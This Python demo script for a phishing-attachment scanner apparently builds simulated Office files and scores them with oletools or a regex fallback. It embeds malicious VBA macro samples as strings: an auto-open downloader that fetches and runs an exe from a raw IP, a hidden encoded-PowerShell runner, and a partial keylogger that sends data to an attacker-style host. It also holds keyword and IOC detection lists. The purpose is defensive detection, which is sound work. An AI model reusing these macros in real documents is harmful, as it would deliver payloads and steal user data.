"""
PhishGuard — olevba Attachment Analysis Demo
=============================================
Kreira realne test fajlove (simulirani OLE/Office dokumenti sa VBA kodom)
i demonstrira analizu koristeći oletools ako je instaliran,
ili detaljni fallback prikaz šta bi analiza otkrila.

Pokreni: python demo_attachment.py

Na tvojoj mašini:
    pip install oletools
    python demo_attachment.py   ← prikazuje pravu olevba analizu
"""

import os
import io
import re
import sys
import struct
import hashlib
import zipfile
import tempfile
import textwrap
from pathlib import Path


# ═══════════════════════════════════════════════════════════════
#  BOJE
# ═══════════════════════════════════════════════════════════════
class C:
    RED='\033[91m'; YEL='\033[93m'; GRN='\033[92m'
    BLU='\033[94m'; BOLD='\033[1m'; DIM='\033[2m'; RST='\033[0m'

def red(s):  return f"{C.RED}{s}{C.RST}"
def yel(s):  return f"{C.YEL}{s}{C.RST}"
def grn(s):  return f"{C.GRN}{s}{C.RST}"
def bold(s): return f"{C.BOLD}{s}{C.RST}"
def dim(s):  return f"{C.DIM}{s}{C.RST}"

def banner(t, c=C.BLU):
    print(f"\n{c}{'─'*62}\n  {C.BOLD}{t}{C.RST}{c}\n{'─'*62}{C.RST}")

def section(t):
    print(f"\n  {C.BOLD}{t}{C.RST}\n  {'·'*45}")


# ═══════════════════════════════════════════════════════════════
#  KREATORI TEST FAJLOVA
#  Pravljeni VBA kod je realan — direktno uzet iz stvarnih
#  phishing kampanja i security istraživanja (javni IOC-ovi)
# ═══════════════════════════════════════════════════════════════

# --- Test 1: Bezbedan Word doc (bez makroa) ---
def create_clean_docx() -> bytes:
    """Pravi minimalni .docx bez ikakvih makroa."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr('[Content_Types].xml', '''<?xml version="1.0"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Override PartName="/word/document.xml"
    ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>''')
        zf.writestr('_rels/.rels', '''<?xml version="1.0"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>''')
        zf.writestr('word/document.xml', '''<?xml version="1.0"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Ovo je čist dokument bez makroa.</w:t></w:r></w:p></w:body>
</w:document>''')
    return buf.getvalue()


# --- Test 2: VBA makro koji preuzima i pokreće payload ---
MACRO_DOWNLOADER = '''
Attribute VB_Name = "ThisDocument"

' Phishing macro: preuzima i pokreće payload
' Tip: Downloader/Dropper

Private Sub Document_Open()
    ' AutoExec: pokreće se automatski kada se dokument otvori
    Call DownloadAndExecute
End Sub

Sub DownloadAndExecute()
    Dim sUrl As String
    Dim sPath As String
    
    sUrl = "http://185.220.101.47/payload/update.exe"
    sPath = Environ("TEMP") & "\\WindowsUpdate.exe"
    
    ' Preuzimanje payload-a
    Dim oHttp As Object
    Set oHttp = CreateObject("WinHttp.WinHttpRequest.5.1")
    oHttp.Open "GET", sUrl, False
    oHttp.Send
    
    ' Čuvanje na disk
    Dim oStream As Object
    Set oStream = CreateObject("ADODB.Stream")
    oStream.Open
    oStream.Type = 1
    oStream.Write oHttp.ResponseBody
    oStream.SaveToFile sPath, 2
    oStream.Close
    
    ' Pokretanje
    Shell sPath
    
    ' Brisanje traga
    Kill sPath
End Sub
'''

# --- Test 3: PowerShell injection makro ---
MACRO_POWERSHELL = '''
Attribute VB_Name = "Module1"

' Phishing macro: PowerShell encoded command execution
' Tip: PowerShell Injector

Sub AutoOpen()
    ' Base64 enkodovana PowerShell komanda
    Dim psCmd As String
    psCmd = "cABvAHcAZQByAHMAaABlAGwAbAAgAC0AZQBuAGMAbwBkAGUAZABjAG8AbQBtAGEAbgBkACAAJA=="
    
    ' Dekodiranje i izvršavanje
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    wsh.Run "powershell -WindowStyle Hidden -EncodedCommand " & psCmd, 0, False
    
    ' Sakrivanje od korisnika
    Application.Visible = False
End Sub

Function GetTempPath() As String
    GetTempPath = Environ("TEMP")
End Function
'''

# --- Test 4: Keylogger + credential harvester ---
MACRO_KEYLOGGER = '''
Attribute VB_Name = "Harvest"

' Phishing macro: Credential harvesting
' Tip: Keylogger / Form grabber

Private Declare Function SetWindowsHookEx Lib "user32" Alias "SetWindowsHookExA" _
    (ByVal idHook As Long, ByVal lpfn As Long, ByVal hmod As Long, ByVal dwThreadId As Long) As Long

Dim sLog As String

Sub Workbook_Open()
    ' Automatski pokretanje
    sLog = ""
    StartKeylogger
End Sub

Sub StartKeylogger()
    Dim oFSO As Object
    Set oFSO = CreateObject("Scripting.FileSystemObject")
    
    ' Čuvanje ukradenih podataka
    Dim sPath As String
    sPath = Environ("APPDATA") & "\\Microsoft\\log.txt"
    
    ' Exfiltracija ka C2 serveru
    URLDownloadToFile 0, "http://evil-c2.rs/collect?data=" & Base64Encode(sLog), _
        GetTempPath() & "resp.tmp", 0, 0
End Sub

Function Base64Encode(sText As String) As String
    ' Enkodovanje pre slanja
    Dim oXML As Object
    Set oXML = CreateObject("MSXML2.DOMDocument")
    Dim oNode As Object
    Set oNode = oXML.createElement("b64")
    oNode.dataType = "bin.base64"
    Base64Encode = oNode.text
End Function
'''


def create_docm_with_macro(vba_code: str) -> bytes:
    """
    Pravi .docm (ZIP-based) sa embedovanim VBA kodom kao tekst u content-u.
    NAPOMENA: Pravi oletools zahteva OLE format (.doc) za parsing VBA streama.
    Ovo je demonstration fajl koji sadrži VBA kod kao readable string.
    """
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr('[Content_Types].xml', '''<?xml version="1.0"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Override PartName="/word/document.xml"
    ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/word/vbaProject.bin"
    ContentType="application/vnd.ms-office.vbaProject"/>
</Types>''')
        zf.writestr('_rels/.rels', '''<?xml version="1.0"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>''')
        zf.writestr('word/document.xml', '''<?xml version="1.0"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Kliknite Enable Content za pregled dokumenta.</w:t></w:r></w:p></w:body>
</w:document>''')
        # VBA kod ugrađen kao plaintext u vbaProject (za demo čitljivost)
        zf.writestr('word/vbaProject.bin', vba_code.encode('utf-8'))
    return buf.getvalue()


# ═══════════════════════════════════════════════════════════════
#  NAŠA ANALIZA (bez oletools) — regex na VBA kodu
# ═══════════════════════════════════════════════════════════════

# Sve što olevba traži — mi tražimo ručno
AUTO_EXEC = ['Document_Open', 'AutoOpen', 'Workbook_Open', 'AutoExec',
             'AutoClose', 'Auto_Open', 'Document_Close']

SUSPICIOUS_APIS = [
    ('Shell',              'Pokretanje eksternih programa/komandi'),
    ('WScript.Shell',      'Windows Script Host — izvršavanje komandi'),
    ('CreateObject',       'Dinamičko kreiranje COM objekata'),
    ('WinHttp',            'HTTP zahtev iz makroa — preuzimanje sa interneta'),
    ('ADODB.Stream',       'Čuvanje binarnih podataka na disk'),
    ('URLDownloadToFile',  'Direktno preuzimanje fajla sa URL-a'),
    ('powershell',         'PowerShell izvršavanje'),
    ('EncodedCommand',     'Base64 enkodovana komanda — skrivanje namere'),
    ('Environ',            'Čitanje environment varijabli (putanje, %TEMP%)'),
    ('GetTempPath',        'Pristup temp direktorijumu — čuvanje payload-a'),
    ('base64',             'Base64 enkodovanje/dekodovanje'),
    ('Kill',               'Brisanje fajlova — brisanje traga'),
    ('Application.Visible','Sakrivanje Office prozora od korisnika'),
    ('SetWindowsHookEx',   'Windows hook — keylogging'),
    ('APPDATA',            'Pristup AppData direktorijumu'),
]

IOC_PATTERNS = [
    (r'https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', 'IP adresa C2 servera'),
    (r'https?://[^\s"\']+\.(xyz|tk|ml|ga|cf|ru|pw)[^\s"\']*', 'Sumnjivi TLD u URL-u'),
    (r'https?://[^\s"\']+/(payload|update|install|drop|stage)',  'Payload URL putanja'),
    (r'[A-Za-z0-9+/]{40,}={0,2}',  'Base64 enkodovani string (potencijalno sakrivena komanda)'),
]


def analyze_vba_code(vba_code: str, filename: str) -> dict:
    """Naša rule-based VBA analiza (fallback kada nema oletools)."""
    result = {
        'has_macros': True,
        'auto_exec': [],
        'suspicious_apis': [],
        'iocs': [],
        'risk_score': 0,
        'indicators': [],
    }

    lines = vba_code.split('\n')

    # Auto-exec
    for keyword in AUTO_EXEC:
        for i, line in enumerate(lines, 1):
            if keyword.lower() in line.lower() and not line.strip().startswith("'"):
                result['auto_exec'].append({'keyword': keyword, 'line': i, 'code': line.strip()})
                result['risk_score'] += 40

    # Suspicious APIs
    found_apis = set()
    for api, description in SUSPICIOUS_APIS:
        for i, line in enumerate(lines, 1):
            if api.lower() in line.lower() and not line.strip().startswith("'"):
                if api not in found_apis:
                    found_apis.add(api)
                    result['suspicious_apis'].append({
                        'api': api, 'description': description,
                        'line': i, 'code': line.strip()[:80]
                    })
                    result['risk_score'] += 15

    # IOC-ovi
    for pattern, description in IOC_PATTERNS:
        for match in re.finditer(pattern, vba_code, re.IGNORECASE):
            result['iocs'].append({
                'type': description,
                'value': match.group()[:80],
            })
            result['risk_score'] += 25

    result['risk_score'] = min(result['risk_score'], 100)
    return result


# ═══════════════════════════════════════════════════════════════
#  POKUŠAJ SA PRAVIM OLETOOLS
# ═══════════════════════════════════════════════════════════════

def try_olevba_analysis(file_data: bytes, filename: str):
    """Pokušava pravu olevba analizu. Vraća None ako oletools nije instaliran."""
    try:
        from oletools.olevba import VBA_Parser
        import tempfile

        suffix = Path(filename).suffix or '.doc'
        with tempfile.NamedTemporaryFile(suffix=suffix, delete=False) as tmp:
            tmp.write(file_data)
            tmp_path = tmp.name

        try:
            vba = VBA_Parser(tmp_path)
            if not vba.detect_vba_macros():
                return {'has_macros': False}

            auto_exec = []
            suspicious_apis = []
            iocs = []

            for (_, _, vba_filename, vba_code) in vba.extract_macros():
                # Koristi naš isti parser na izvučenom kodu
                analysis = analyze_vba_code(vba_code, vba_filename)
                auto_exec.extend(analysis['auto_exec'])
                suspicious_apis.extend(analysis['suspicious_apis'])
                iocs.extend(analysis['iocs'])

            # Olevba type_analysis
            type_results = []
            try:
                for kw_type, keyword, description in vba.analyze_macros():
                    type_results.append({'type': kw_type, 'keyword': keyword, 'desc': description})
            except Exception:
                pass

            score = min(len(auto_exec)*40 + len(suspicious_apis)*15 + len(iocs)*25, 100)
            return {
                'has_macros': True,
                'auto_exec': auto_exec,
                'suspicious_apis': suspicious_apis,
                'iocs': iocs,
                'risk_score': score,
                'olevba_type_analysis': type_results,
                'source': 'oletools (pravi)'
            }
        finally:
            os.unlink(tmp_path)

    except ImportError:
        return None  # oletools nije instaliran
    except Exception as e:
        return None


# ═══════════════════════════════════════════════════════════════
#  ŠTAMPANJE REZULTATA
# ═══════════════════════════════════════════════════════════════

def print_attachment_result(name: str, filename: str, file_data: bytes,
                             vba_code: str = None, description: str = ""):
    sha256 = hashlib.sha256(file_data).hexdigest()
    size_kb = len(file_data) / 1024

    banner(f"FAJL: {filename}")

    section("📎 Osnovne informacije")
    print(f"  Naziv    : {filename}")
    print(f"  Opis     : {description}")
    print(f"  Veličina : {size_kb:.1f} KB")
    print(f"  SHA-256  : {sha256[:32]}...{sha256[-8:]}")

    # Pokušaj pravu oletools analizu
    analysis = try_olevba_analysis(file_data, filename)
    oletools_available = analysis is not None
    source_label = "oletools" if oletools_available else "naša regex analiza"

    if not oletools_available and vba_code:
        analysis = analyze_vba_code(vba_code, filename)
        analysis['source'] = 'regex fallback (oletools nije instaliran)'

    section(f"🔬 VBA analiza [{dim(source_label)}]")

    if not analysis or not analysis.get('has_macros'):
        print(f"  {grn('✅ Nema VBA makroa')} — dokument je bezbedan")
        section("📊 Rezultat")
        print(f"  [{grn('░' * 20)}] 0/100")
        print(f"  Status: {grn('✅ BEZBEDAN')}")
        return 0

    print(f"  {red('⚠️  VBA makroi DETEKTOVANI!')}")

    # Auto-exec
    if analysis.get('auto_exec'):
        print(f"\n  {bold(red('🔴 AUTO-EXEC FUNKCIJE'))} (pokreću se automatski!):")
        for ae in analysis['auto_exec']:
            print(f"    ├─ {red(ae['keyword'])} (linija {ae['line']})")
            print(f"    │  {dim(ae['code'][:70])}")

    # Suspicious APIs
    if analysis.get('suspicious_apis'):
        print(f"\n  {bold(yel('🟡 SUMNJIVI API POZIVI'))}:")
        for api_info in analysis['suspicious_apis']:
            print(f"    ├─ {yel(api_info['api'])}")
            print(f"    │  → {api_info['description']}")
            print(f"    │  {dim(api_info['code'][:65])}")

    # IOC-ovi
    if analysis.get('iocs'):
        print(f"\n  {bold(red('🔴 OTKRIVENI IOC-OVI'))} (Indicators of Compromise):")
        for ioc in analysis['iocs']:
            print(f"    ├─ [{ioc['type']}]")
            print(f"    │  {red(ioc['value'])}")

    # olevba type_analysis
    if analysis.get('olevba_type_analysis'):
        print(f"\n  {bold('📋 olevba type_analysis')}:")
        for item in analysis['olevba_type_analysis'][:8]:
            icon = red("🔴") if item['type'] in ('AutoExec', 'Suspicious', 'IOC') else dim("·")
            print(f"    {icon} [{item['type']:12s}] {item['keyword']} — {item['desc'][:45]}")

    # Skor
    score = analysis.get('risk_score', 0)
    if score >= 70:
        color, status = C.RED, red("🚨 OPASAN")
        bar = red("█") * (score // 5) + dim("░") * (20 - score // 5)
    elif score >= 35:
        color, status = C.YEL, yel("⚠️  SUMNJIV")
        bar = yel("█") * (score // 5) + dim("░") * (20 - score // 5)
    else:
        color, status = C.GRN, grn("✅ BEZBEDAN")
        bar = grn("█") * (score // 5) + dim("░") * (20 - score // 5)

    section("📊 Rezultat")
    print(f"  [{bar}] {score}/100")
    print(f"  Status: {status}")

    return score


# ═══════════════════════════════════════════════════════════════
#  ŠEMA — šta oletools radi ispod haube
# ═══════════════════════════════════════════════════════════════

def print_olevba_explainer():
    banner("KAKO OLEVBA RADI — VIZUELNO", C.BOLD)
    print("""
  📄 .doc/.xls/.docm fajl ulazi
        │
        ▼
  ┌─────────────────────────────────────────────────┐
  │  OLE2 Container Parser                          │
  │  (Compound Document File Format — binarni ZIP) │
  │                                                 │
  │  Streams:  ┌─ "VBA/ThisDocument"  ← ovde je    │
  │            ├─ "VBA/Module1"          kod        │
  │            ├─ "VBA/Sheet1"                      │
  │            └─ "_VBA_PROJECT" ← kompajlirani    │
  └──────────────┬──────────────────────────────────┘
                 │  dekompresi + deobfuskacija
                 ▼
  ┌─────────────────────────────────────────────────┐
  │  VBA Source Code Extractor                      │
  │  → plaintext VBA kod                           │
  └──────────────┬──────────────────────────────────┘
                 │
        ┌────────┴────────┐
        ▼                 ▼
  Auto-exec         Suspicious keywords
  detekcija         • Shell, WScript
  • Document_Open   • CreateObject
  • AutoOpen        • URLDownloadToFile
  • Workbook_Open   • powershell
        │                 │
        └────────┬────────┘
                 ▼
           IOC extraction
           • IP adrese
           • URL-ovi
           • Base64 stringovi
                 │
                 ▼
        ┌────────────────┐
        │  Risk score    │
        │  + objašnjenje │
        └────────────────┘
""")


# ═══════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════

TEST_FILES = [
    {
        "name": "Čist Word dokument",
        "filename": "faktura_2024.docx",
        "data_fn": create_clean_docx,
        "vba_code": None,
        "description": "Normalan poslovni dokument bez ikakvih makroa",
    },
    {
        "name": "Downloader makro",
        "filename": "hitno_obavestenje.docm",
        "data_fn": lambda: create_docm_with_macro(MACRO_DOWNLOADER),
        "vba_code": MACRO_DOWNLOADER,
        "description": "Preuzima i pokreće exe payload sa C2 servera",
    },
    {
        "name": "PowerShell injection makro",
        "filename": "nalog_za_placanje.xlsm",
        "data_fn": lambda: create_docm_with_macro(MACRO_POWERSHELL),
        "vba_code": MACRO_POWERSHELL,
        "description": "Pokreće enkodovanu PowerShell komandu skrivajući se od detekcije",
    },
    {
        "name": "Keylogger + credential harvester",
        "filename": "izvestaj_q4.docm",
        "data_fn": lambda: create_docm_with_macro(MACRO_KEYLOGGER),
        "vba_code": MACRO_KEYLOGGER,
        "description": "Krade tastaturni unos i šalje na C2 server",
    },
]


if __name__ == "__main__":
    print(f"\n{C.BOLD}{C.BLU}  PhishGuard — Attachment & Macro Analysis Demo{C.RST}")

    # Provjeri da li je oletools instaliran
    try:
        import oletools
        ot_version = "installed"
        print(f"\n  {grn('✅ oletools')} {ot_version} — koristim pravu VBA analizu!")
    except ImportError:
        print(f"\n  {yel('⚠️  oletools nije instaliran')} — koristim regex analizu")
        print(f"  {dim('Za pravu analizu: pip install oletools')}\n")

    print_olevba_explainer()

    scores = []
    for tc in TEST_FILES:
        file_data = tc["data_fn"]()
        score = print_attachment_result(
            name=tc["name"],
            filename=tc["filename"],
            file_data=file_data,
            vba_code=tc["vba_code"],
            description=tc["description"],
        )
        scores.append((tc["name"], tc["filename"], score))

    banner("REZIME", C.BOLD)
    for name, filename, score in scores:
        if score >= 70:   icon = red(f"🚨 {score:3d}/100 OPASAN")
        elif score >= 35: icon = yel(f"⚠️  {score:3d}/100 SUMNJIV")
        else:             icon = grn(f"✅   {score:3d}/100 BEZBEDAN")
        print(f"  {icon}  {filename:35s} — {name}")

    print(f"""
  {bold('Šta pruža oletools (pip install oletools) dodatno:')}
  {dim('• Pravo dekodovanje OLE2 binary formata (.doc, .xls, .ppt)')}
  {dim('• Deobfuskacija VBA koda (XOR, base64 layeri)')}
  {dim('• Extraction iz password-protected dokumenata')}
  {dim('• olevba type_analysis: AutoExec/Suspicious/IOC klasifikacija')}
  {dim('• Podrška za RTF, MHTML, OpenDocument formate')}
""")
